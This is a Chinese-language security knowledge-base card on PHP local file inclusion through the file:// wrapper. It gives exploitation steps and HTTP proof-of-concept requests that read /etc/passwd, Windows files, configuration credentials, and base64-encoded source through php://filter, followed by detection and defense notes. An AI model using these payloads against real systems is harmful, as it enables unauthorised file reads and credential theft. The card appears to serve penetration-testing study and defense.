---
id: web-php-file-inclusion-file-wrapper-local-read
title: file:// 伪协议包含读取本地文件：allow_url_fopen/allow_url_include 双 off 仍可用的 LFI 读取原语
type: scenario
domain: web
path: web/php/file-inclusion
technique: file-wrapper-local-file-read
aliases:
- file:// 伪协议
- page=file://
- include file wrapper
- file:///etc/passwd
tags:
- php
- file-inclusion
- lfi
- file-wrapper
- file-read
severity: high
confidence: medium
status: verified
created: '2026-11-14'
updated: '2026-11-14'
verification:
  verified_by: verifier-V726
  verified_at: '2026-11-14T04:58:22+08:00'
  notes: 已对照原文与全部21张图核对：图18 page=file://d:\1.txt 直接读出 D:\1.txt 内容 hack，印证 file:// 本地包装器读取；原文明确『在双off的情况下也可使用』与卡内不受 allow_url_fopen/allow_url_include 影响的表述一致；图19/20 的 php://filter 读源码与卡内步骤4组合用法相符。跨目录读细节（Linux /etc/passwd）为通用扩展，非原文实测。原文未显式标注受影响版本，不设 affected_versions。未验证点：靶场未复跑
---

## 一句话结论

当 include 参数可控但 `../` 被过滤或需要绝对路径时，可以用 `file://` 包装器直接指定本地文件（Windows `file://d:\1.txt`、Linux `file:///etc/passwd`），`file://` 属本地包装器，不受 `allow_url_fopen`/`allow_url_include` 关闭影响，能稳定读出文件内容。

## 原理

- `file://` 是 PHP 内置的本地流包装器（`file:///absolute/path` 或 Windows 的 `file://d:\path`），映射到本地文件系统，不是“远程 URL”，因此 `allow_url_fopen=Off`、`allow_url_include=Off` 时依然在 include 中可用。
- 与直接写绝对路径（`?page=/etc/passwd`）相比，`file://` 的价值在于绕过只过滤 `../` 或要求路径前缀/后缀的检查，并明确指定绝对路径；部分过滤规则只把含 `://` 的输入当 URL 拦 http(s)，会漏掉 file。
- include 一个纯文本文件时内容原样输出（可作为任意文件读取）；若文件内容含可写 PHP 代码则会被执行（file 包装器本身不写文件）。

## 触发条件

- 用户可控参数进入 include/require，且过滤规则允许（或未识别）`file://`。
- 目标进程对目标文件有读权限；`open_basedir` 未限制到目标路径之外（本包装器不能绕过 open_basedir）。
- 纯读取用途不要求任何 allow_url_* 开关。

## 利用步骤

1. 确认 LFI：`?page=index.php` 正常、`?page=../../../../etc/passwd` 也能读，说明直接拼路径成立。
2. 若 `../` 被过滤，改用绝对路径包装器：Linux `?page=file:///etc/passwd`；Windows `?page=file://d:\1.txt`（也可 `file:///d:/1.txt`）。
3. 读配置文件取凭据（如 `config.php`、`database.php`、`web.config`），必要时配合 `php://filter` 读 PHP 源码（file 读取 PHP 源码时 include 会执行，纯文本才原样输出）。
4. 要回显源码而非执行时，叠加 `php://filter`：`php://filter/convert.base64-encode/resource=file:///var/www/config.php`（部分环境下 resource 里允许 file://）。

## PoC

```http
GET /vulnerabilities/fi/?page=file:///etc/passwd HTTP/1.1
Host: target
```

```http
GET /vulnerabilities/fi/?page=file://d:\1.txt HTTP/1.1
Host: target
```

## 变体与关联

- 变体：`file://localhost/etc/passwd`、`file:///C:/Windows/win.ini`（Windows 验证路径）。
- 变体：与 `php://filter` 组合读 PHP 源码，避免 include 执行源码中的代码。
- 关联：[[web-php-file-inclusion-php-filter-resource-check-bypass]]（php://filter base64 读源码）、[[web-generic-file-inclusion-windows-backslash-download-traversal]]（同类本地读取但走下载接口）。
- 边界：`open_basedir` 限制、SELinux/文件权限、禁用 `file://` 包装器（`open_basedir` 或自定义流封装）时不可用；include 可执行文件内容时输出可能被二进制污染。

## 检测与防御

- 检测：include 参数出现 `file://`、`file:///`、`file://localhost` 等；读取 `/etc/passwd`、`win.ini`、配置文件等高价值路径。
- 防御：include 参数白名单固定映射，禁止任何带 scheme 的输入；`open_basedir` 限定目录；Web 进程最小读权限；WAF 拦截 `file://`、`php://`、`data://` 等包装器关键字。
